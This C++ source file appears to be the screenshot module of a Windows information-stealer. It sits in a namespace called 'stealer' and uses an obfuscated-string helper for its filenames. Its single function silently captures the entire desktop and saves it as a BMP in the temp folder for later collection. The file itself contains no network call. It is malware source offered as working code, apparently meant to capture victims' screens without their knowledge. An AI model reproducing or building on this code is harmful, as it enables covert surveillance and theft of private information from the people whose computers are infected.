#include "screenshot.hpp"
#include "../util/xstr.hpp"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <vector>

namespace fs = std::filesystem;

namespace stealer {

std::string take_screenshot() {
    HDC hdc  = GetDC(nullptr);
    HDC mdc  = CreateCompatibleDC(hdc);
    int w    = GetSystemMetrics(SM_CXVIRTUALSCREEN);
    int h    = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    HBITMAP hbm = CreateCompatibleBitmap(hdc, w, h);
    SelectObject(mdc, hbm);
    BitBlt(mdc, 0, 0, w, h, hdc, 0, 0, SRCCOPY);

    fs::path tmp = fs::temp_directory_path() /
                   (XS("sc_") + std::to_string(GetTickCount64()) + XS(".bmp"));

    BITMAPFILEHEADER bfh{}; BITMAPINFOHEADER bih{};
    bih.biSize=sizeof(bih); bih.biWidth=w; bih.biHeight=-h;
    bih.biPlanes=1; bih.biBitCount=24; bih.biCompression=BI_RGB;
    DWORD row=((w*3+3)&~3); bih.biSizeImage=row*h;
    bfh.bfType=0x4D42; bfh.bfOffBits=sizeof(bfh)+sizeof(bih);
    bfh.bfSize=bfh.bfOffBits+bih.biSizeImage;

    std::vector<uint8_t> px(bih.biSizeImage);
    GetDIBits(mdc,hbm,0,h,px.data(),reinterpret_cast<BITMAPINFO*>(&bih),DIB_RGB_COLORS);

    std::ofstream f(tmp, std::ios::binary);
    f.write(reinterpret_cast<char*>(&bfh),sizeof(bfh));
    f.write(reinterpret_cast<char*>(&bih),sizeof(bih));
    f.write(reinterpret_cast<char*>(px.data()),px.size());

    DeleteObject(hbm); DeleteDC(mdc); ReleaseDC(nullptr,hdc);
    return tmp.string();
}

} // namespace stealer